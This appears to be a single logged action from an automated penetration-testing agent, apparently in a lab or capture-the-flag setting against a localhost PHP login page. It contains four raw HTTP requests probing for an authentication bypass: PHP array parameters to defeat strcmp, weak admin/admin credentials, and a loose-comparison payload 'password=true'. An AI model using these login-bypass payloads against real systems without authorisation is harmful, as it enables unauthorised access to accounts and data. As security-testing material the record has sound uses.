# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"若 strcmp/比较函数接受数组，响应不再出现 not the admin","identifier":"pwd_array","params":{"keyword":"not the admin","max-body-size":600,"packet":"GET /index.php?username=admin\u0026password[]=1 HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0\r\n\r\n","timeout":10},"reason":"测试 password 数组绕过 strcmp/hash 比较","tool_name":"do_http_request"},{"expectations":"若 username 校验对数组宽松，响应变化","identifier":"user_array","params":{"keyword":"not the admin","max-body-size":600,"packet":"GET /index.php?username[]=admin\u0026password=1 HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0\r\n\r\n","timeout":10},"reason":"测试 username 数组绕过","tool_name":"do_http_request"},{"expectations":"若默认口令正确，出现登录成功内容","identifier":"weak_admin","params":{"keyword":"not the admin","max-body-size":600,"packet":"GET /index.php?username=admin\u0026password=admin HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0\r\n\r\n","timeout":10},"reason":"测试弱口令 admin/admin","tool_name":"do_http_request"},{"expectations":"若用 == 比较且 password 为弱类型，可能通过","identifier":"bool_true","params":{"keyword":"not the admin","max-body-size":600,"packet":"GET /index.php?username=admin\u0026password=true HTTP/1.1\r\nHost: 127.0.0.1:32964\r\nUser-Agent: Mozilla/5.0\r\n\r\n","timeout":10},"reason":"测试 PHP 宽松比较 payload password=true","tool_name":"do_http_request"}],"identifier":"array_bypass_probe"}
```

